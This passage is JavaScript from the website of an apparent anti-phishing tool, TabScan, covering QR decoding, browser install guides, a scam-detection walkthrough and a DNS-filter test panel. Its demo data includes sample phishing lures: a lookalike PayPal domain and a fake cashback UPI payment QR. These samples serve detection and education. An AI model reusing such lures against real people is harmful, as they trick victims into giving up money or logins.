          const w = Math.max(64, Math.round(video.videoWidth * scale));
          const h = Math.max(64, Math.round(video.videoHeight * scale));
          canvas.width = w;
          canvas.height = h;
          ctx.drawImage(video, 0, 0, w, h);
          const decoded = await decodeDual(w, h);
          if (decoded) handleDecoded(decoded);
        }, 320);
      } catch {
        $("cam-status-pill").textContent = "Camera blocked — try Upload QR Photo";
      }
    });

    $("cam-stop-btn")?.addEventListener("click", stopCam);

    $("cam-upload-input")?.addEventListener("change", (e) => {
      const file = e.target.files?.[0];
      if (!file) return;
      const reader = new FileReader();
      reader.onload = () => {
        const img = new Image();
        img.onload = async () => {
          const pad = 20;
          const scale = Math.min(1, 1100 / Math.max(img.width, img.height));
          const dw = Math.max(64, Math.round(img.width * scale));
          const dh = Math.max(64, Math.round(img.height * scale));
          canvas.width = dw + pad * 2;
          canvas.height = dh + pad * 2;
          ctx.fillStyle = "#ffffff";
          ctx.fillRect(0, 0, canvas.width, canvas.height);
          ctx.drawImage(img, pad, pad, dw, dh);
          let decoded = await decodeDual(canvas.width, canvas.height);
          if (!decoded) {
            canvas.width = dw;
            canvas.height = dh;
            ctx.drawImage(img, 0, 0, dw, dh);
            decoded = await decodeDual(dw, dh);
          }
          if (decoded) {
            handleDecoded(decoded);
          } else {
            $("cam-status-pill").textContent = "No readable QR found in image";
          }
        };
        img.src = String(reader.result || "");
      };
      reader.readAsDataURL(file);
      e.target.value = "";
    });

    $("cam-open-btn")?.addEventListener("click", () => {
      if (state.currentCamAnalysis) openTargetSafely(state.currentCamAnalysis);
    });

    renderCamRecent();
  }

  /* ==========================================================================
     6. DEDICATED MULTI-BROWSER DOWNLOADS PAGE LOGIC
     ========================================================================== */
  const BROWSER_GUIDES = {
    chrome: {
      name: "Google Chrome",
      url: "chrome://extensions",
      devNote: "Enable the Developer mode switch in the top-right corner of the extensions page.",
    },
    brave: {
      name: "Brave Browser",
      url: "brave://extensions",
      devNote: "Toggle Developer mode ON in the top-right corner of Brave's extensions page.",
    },
    edge: {
      name: "Microsoft Edge",
      url: "edge://extensions",
      devNote: "Turn on Developer mode in the left-hand sidebar (or top-right depending on Edge version).",
    },
    arc: {
      name: "Arc Browser",
      url: "arc://extensions",
      devNote: "Enable Developer mode in the top-right corner, then load the extracted TabScan folder.",
    },
    opera: {
      name: "Opera & Opera GX",
      url: "opera://extensions",
      devNote: "Enable Developer mode at the top-right of Opera's extensions manager, then click Load unpacked.",
    },
    vivaldi: {
      name: "Vivaldi",
      url: "vivaldi://extensions",
      devNote: "Enable Developer mode in the top-right of Vivaldi's extensions view and select the extracted folder.",
    },
  };

  function initDownloadsPage() {
    const guideBox = $("install-guide-box");
    if (!guideBox) return;

    function selectBrowser(key) {
      const info = BROWSER_GUIDES[key] || BROWSER_GUIDES.chrome;
      document.querySelectorAll("[data-browser-card]").forEach((card) => {
        card.classList.toggle("is-selected", card.dataset.browserCard === key);
      });
      $("guide-browser-tag").textContent = `GUIDED INSTALL \u2022 ${info.name.toUpperCase()}`;
      $("guide-browser-title").textContent = `Installing TabScan in ${info.name}`;
      $("guide-ext-url").textContent = info.url;
      $("guide-dev-note").textContent = info.devNote;
      const copyBtn = $("guide-copy-btn");
      if (copyBtn) {
        copyBtn.dataset.copyUrl = info.url;
        copyBtn.querySelector("span").textContent = `Copy ${info.url}`;
      }
    }

    document.querySelectorAll("[data-browser-select]").forEach((btn) => {
      btn.addEventListener("click", () => {
        selectBrowser(btn.dataset.browserSelect);
        guideBox.scrollIntoView({ behavior: "smooth", block: "nearest" });
      });
    });

    document.querySelectorAll("[data-copy-url], #guide-copy-btn").forEach((btn) => {
      btn.addEventListener("click", async () => {
        const url = btn.dataset.copyUrl || $("guide-ext-url")?.textContent || "chrome://extensions";
        const labelSpan = btn.querySelector("span");
        const prev = labelSpan ? labelSpan.textContent : btn.textContent;
        try {
          await navigator.clipboard.writeText(url);
          if (labelSpan) labelSpan.textContent = `Copied ${url}!`;
          else btn.textContent = "Copied!";
        } catch {
          if (labelSpan) labelSpan.textContent = url;
          else btn.textContent = url;
        }
        window.setTimeout(() => {
          if (labelSpan) labelSpan.textContent = prev;
          else btn.textContent = prev;
        }, 1600);
      });
    });

    selectBrowser("chrome");
  }

  /* ==========================================================================
     3B. INTERACTIVE "HOW DOES IT WORK EXACTLY?" WALKTHROUGH
     ========================================================================== */
  const WALK_SCENARIOS = {
    bank: {
      verdictClass: "dangerous",
      verdictText: "RESULT: UNSAFE (1/100)",
      scenario: 'Example: Button says "PayPal Security" but links to https://paypa1-account-verify.top/login',
      preset: "paypal-spoof",
      steps: [
        ["STEP 01 \u2022 SPOTS IT", "Watches link & text", "Reads the button text ('PayPal') and the real web address behind it as you browse.", "Anchor mismatch flagged"],
        ["STEP 02 \u2022 UNWRAPS IT", "Follows any redirects", "Checks if the link bounces through a shortener or sketchy redirect before opening.", "Direct .top host checked"],
        ["STEP 03 \u2022 SCORES CLUES", "Checks 25+ scam signals", "Spots 'paypa1' (number 1 instead of l), a high-risk .top ending, and login bait words.", "99% scam probability"],
        ["STEP 04 \u2022 LOOPING ML", "Warns & updates Looping ML", "Shows a compact warning card with simple words—then feeds this scam into the Looping Feedback ML Model.", "Looping ML updated"],
      ],
    },
    upi: {
      verdictClass: "caution",
      verdictText: "RESULT: WARNING (UPI TRAP)",
      scenario: 'Example: QR code reads upi://pay?pa=refund-support@ybl&pn=Instant%20Cashback&am=4999',
      preset: "upi-scam",
      steps: [
        ["STEP 01 \u2022 DECODES QR", "Reads payment QR matrix", "Automatically extracts the hidden upi:// payment link from the image on screen.", "UPI payment detected"],
        ["STEP 02 \u2022 READS FIELDS", "Pulls out receiver & amount", "Unpacks who receives the money ('Instant Cashback'), VPA ID, and exact amount (4999 INR).", "Fields surfaced clearly"],
        ["STEP 03 \u2022 SPOTS TRAP", "Checks cashback/prize bait", "Flags 'Cashback' and 'Claim Prize' wording—receiving money never requires approving a pay QR.", "Payment lure detected"],
        ["STEP 04 \u2022 WARNS YOU", "Explains in simple words", "Shows the exact receiver and amount on screen so you don't accidentally send money.", "Plain-English summary"],
      ],
    },
    wifi: {
      verdictClass: "caution",
      verdictText: "RESULT: SUSPICIOUS WI-FI",
      scenario: 'Example: QR sticker reads WIFI:T:nopass;S:Airport_Free_WiFi;;',
      preset: "wifi-open",
      steps: [
        ["STEP 01 \u2022 DECODES QR", "Reads Wi-Fi config QR", "Decodes the WIFI: string automatically from a webpage image or printed photo.", "Wi-Fi payload parsed"],
        ["STEP 02 \u2022 READS SETTINGS", "Extracts network & security", "Checks network name ('Airport_Free_WiFi') and encryption type ('Open / Unencrypted').", "Encryption: NONE"],
        ["STEP 03 \u2022 CHECKS RISK", "Flags open hotspot risk", "Unencrypted Wi-Fi lets nearby strangers snoop on traffic or set up fake 'evil-twin' hotspots.", "Public trap flagged"],
        ["STEP 04 \u2022 ADVISES YOU", "Caution card shown", "Warns you clearly before your device joins an unencrypted network automatically.", "Logged to local vault"],
      ],
    },
    camera: {
      verdictClass: "safe",
      verdictText: "WORKS ON CAMERA & PHOTOS",
      scenario: "Example: Pointing your webcam at a cafe menu, event poster, or uploading a dark-mode QR screenshot",
      tab: "camera",
      steps: [
        ["STEP 01 \u2022 CAPTURES FRAME", "Webcam or photo upload", "Click 'Camera QR' in TabScan or upload any screenshot—even inverted white-on-black QRs.", "16px quiet-zone added"],
        ["STEP 02 \u2022 DUAL DECODE", "Reads tricky QR prints", "Uses built-in BarcodeDetector plus jsQR fallback locally inside your browser.", "Decoded 100% locally"],
        ["STEP 03 \u2022 FULL CHECK", "Runs all 25+ safety clues", "Checks final destination, brand spoofing, malware feeds, and past scam fingerprints.", "Trust score 0\u2013100"],
        ["STEP 04 \u2022 ONE-CLICK OPEN", "Open safely when ready", "Displays what the QR opens in plain English with an Open button and safety prompt if risky.", "Saved to 500 MB log"],
      ],
    },
    safe: {
      verdictClass: "safe",
      verdictText: "RESULT: SAFE (99/100)",
      scenario: "Example: Visiting or scanning https://www.google.com/ during everyday browsing",
      preset: "safe-google",
      steps: [
        ["STEP 01 \u2022 SPOTS IT", "Watches quietly", "Checks the visible link or QR code automatically in the background.", "URL parsed cleanly"],
        ["STEP 02 \u2022 VERIFIES TRUST", "Confirms HTTPS & domain", "Verifies clean HTTPS, authentic domain, and zero deceptive tricks.", "Verified domain match"],
        ["STEP 03 \u2022 STAYS SILENT", "Zero distracting popups", "Because the score is Safe (76\u2013100), TabScan shows nothing on your webpage.", "0 screen interruptions"],
        ["STEP 04 \u2022 LOOPING ML", "Logs & updates Looping ML", "Records the safe visit in your 500 MB local vault and refines the Looping Feedback ML Model baselines.", "Safe baseline updated"],
      ],
    },
  };

  function initWalkthrough() {
    const grid = $("walk-steps-grid");
    if (!grid) return;

    const pill = $("walk-verdict-pill");
    const scenarioText = $("walk-scenario-text");
    const tryLink = $("walk-try-link");
    const tabs = Array.from(document.querySelectorAll(".walk-tab-btn[data-walk-key]"));
    let activeKey = "bank";

    function renderWalk(key) {
      const data = WALK_SCENARIOS[key] || WALK_SCENARIOS.bank;
      activeKey = key;
      tabs.forEach((btn) => btn.classList.toggle("is-active", btn.dataset.walkKey === key));

      if (pill) {
        pill.className = `verdict-pill ${data.verdictClass}`;
        pill.textContent = data.verdictText;
      }
      if (scenarioText) scenarioText.textContent = data.scenario;

      grid.innerHTML = data.steps
        .map(
          ([num, title, desc, out]) => `
            <article class="walk-step-card">
              <div>
                <div class="walk-step-num">${escapeHtml(num)}</div>
                <h4>${escapeHtml(title)}</h4>
                <p style="margin-top:8px;">${escapeHtml(desc)}</p>
              </div>
              <div class="walk-step-out">${escapeHtml(out)}</div>
            </article>
          `,
        )
        .join("");
    }

    tabs.forEach((btn) => {
      btn.addEventListener("click", () => renderWalk(btn.dataset.walkKey));
    });

    tryLink?.addEventListener("click", (e) => {
      const data = WALK_SCENARIOS[activeKey];
      if (!data) return;
      e.preventDefault();
      if (data.tab) {
        switchTestbenchTab(data.tab);
      } else if (data.preset && PRESETS[data.preset]) {
        const p = PRESETS[data.preset];
        switchTestbenchTab("analyzer");
        setSandboxMode(p.mode);
        if ($("tb-payload-input")) $("tb-payload-input").value = p.payload;
        if ($("tb-anchor-input")) $("tb-anchor-input").value = p.anchor || "";
        runTestbenchAnalysis();
      }
      $("testbench")?.scrollIntoView({ behavior: "smooth" });
    });

    renderWalk("bank");
  }

  function initMobileDnsPanel() {
    const endpointEl = $("dns-endpoint-url");
    if (!endpointEl) return;

    const isLocalHost = /^(localhost|127\.0\.0\.1)$/i.test(window.location.hostname);
    const originForCopy = isLocalHost ? "https://tabscan-psi.vercel.app" : window.location.origin;
    const originForLiveTest = window.location.origin;
    let mode = "standard";

    const modeBtns = Array.from(document.querySelectorAll("[data-dns-mode]"));
    const captionEl = $("dns-mode-caption");
    const iosBtns = [$("dns-ios-profile-btn"), $("dns-ios-card-btn")].filter(Boolean);
    const copyBtn = $("dns-copy-btn");

    const syncDnsModeUi = () => {
      const path = mode === "strict" ? "/dns-query/strict" : "/dns-query";
      const fullUrl = `${originForCopy}${path}`;
      endpointEl.textContent = fullUrl;
      if (copyBtn) copyBtn.dataset.copyUrl = fullUrl;
      const profileHref = isLocalHost
        ? `/tabscan-dns.mobileconfig${mode === "strict" ? "?mode=strict" : ""}`
        : `${originForCopy}/tabscan-dns.mobileconfig${mode === "strict" ? "?mode=strict" : ""}`;
      iosBtns.forEach((a) => {
        a.setAttribute("href", profileHref);
      });
      if (captionEl) {
        captionEl.textContent =
          mode === "strict"
            ? "Strict Mode: Blocks Dangerous phishing/malware domains PLUS elevated suspicious high-abuse TLD domains."
            : "Standard Mode: Blocks confirmed phishing, brand-lookalike (e.g. paypa1-verify.top), IDN homograph & URLhaus malware domains.";
      }
      modeBtns.forEach((b) => b.classList.toggle("is-active", b.dataset.dnsMode === mode));
    };

    modeBtns.forEach((btn) => {
      btn.addEventListener("click", () => {
        mode = btn.dataset.dnsMode === "strict" ? "strict" : "standard";
        syncDnsModeUi();
      });
    });

    copyBtn?.addEventListener("click", async () => {
      const text = endpointEl.textContent || `${originForCopy}/dns-query`;
      const span = copyBtn.querySelector("span");
      const prev = span ? span.textContent : "Copy DNS Link";
      try {
        await navigator.clipboard.writeText(text);
        if (span) span.textContent = "Copied DNS Link!";
      } catch {
        if (span) span.textContent = text;
      }
      window.setTimeout(() => {
        if (span) span.textContent = prev;
      }, 1700);
    });

    const testForm = $("dns-test-form");
    const testInput = $("dns-test-input");
    const testResult = $("dns-test-result");
    const runDnsLookup = async (rawDomain) => {
      const clean = String(rawDomain || "")
        .trim()
        .replace(/^https?:\/\//i, "")
        .split(/[/?#]/)[0]
        .toLowerCase();
      if (!clean || !testResult) return;
      testResult.className = "dns-test-result mono";
      testResult.textContent = `Querying ${originForLiveTest}/dns-query?name=${clean}&mode=${mode} ...`;
      try {
        const res = await fetch(
          `${originForLiveTest}/dns-query?name=${encodeURIComponent(clean)}&type=A&mode=${encodeURIComponent(mode)}`,
          { headers: { Accept: "application/dns-json" } }
        );
        const data = await res.json();
        const ts = data.TabScan || {};
        const firstAns = data.Answer?.[0]?.data || "No A record";
        const reasonSummary = (ts.reasons || []).map((r) => r.title).join(" \u2022 ") || "Clean domain check";
        if (ts.blocked) {
          testResult.className = "dns-test-result mono is-blocked";
          testResult.innerHTML = `<strong>BLOCKED (DNS Sinkhole &rarr; ${escapeHtml(firstAns)})</strong><br/>Verdict: ${escapeHtml(String(ts.verdict || "dangerous").toUpperCase())} \u2022 Score ${escapeHtml(String(ts.score ?? 0))}/100 \u2022 ${escapeHtml(reasonSummary)}`;
        } else {
          testResult.className = "dns-test-result mono is-safe";
          testResult.innerHTML = `<strong>ALLOWED &rarr; ${escapeHtml(firstAns)}</strong><br/>Verdict: ${escapeHtml(String(ts.verdict || "safe").toUpperCase())} \u2022 Score ${escapeHtml(String(ts.score ?? 100))}/100 \u2022 ${escapeHtml(reasonSummary)}`;
        }
      } catch (err) {
        testResult.className = "dns-test-result mono is-blocked";
        testResult.textContent = `DNS lookup failed: ${err instanceof Error ? err.message : String(err)}`;
      }
    };

    testForm?.addEventListener("submit", (e) => {
      e.preventDefault();
      void runDnsLookup(testInput?.value || "");
    });

    document.querySelectorAll(".dns-preset-btn").forEach((btn) => {
      btn.addEventListener("click", () => {
        if (testInput) testInput.value = btn.dataset.dnsSample || "";
        void runDnsLookup(btn.dataset.dnsSample || "");
      });
    });

    syncDnsModeUi();
  }

  document.addEventListener("DOMContentLoaded", () => {
    initGlobalChrome();
    initHeroCircularWheel();
    initWalkthrough();
    initStickyFeatures();
    initTechDial();
    initTestbench();
    initDownloadsPage();
    initMobileDnsPanel();
  });
})();
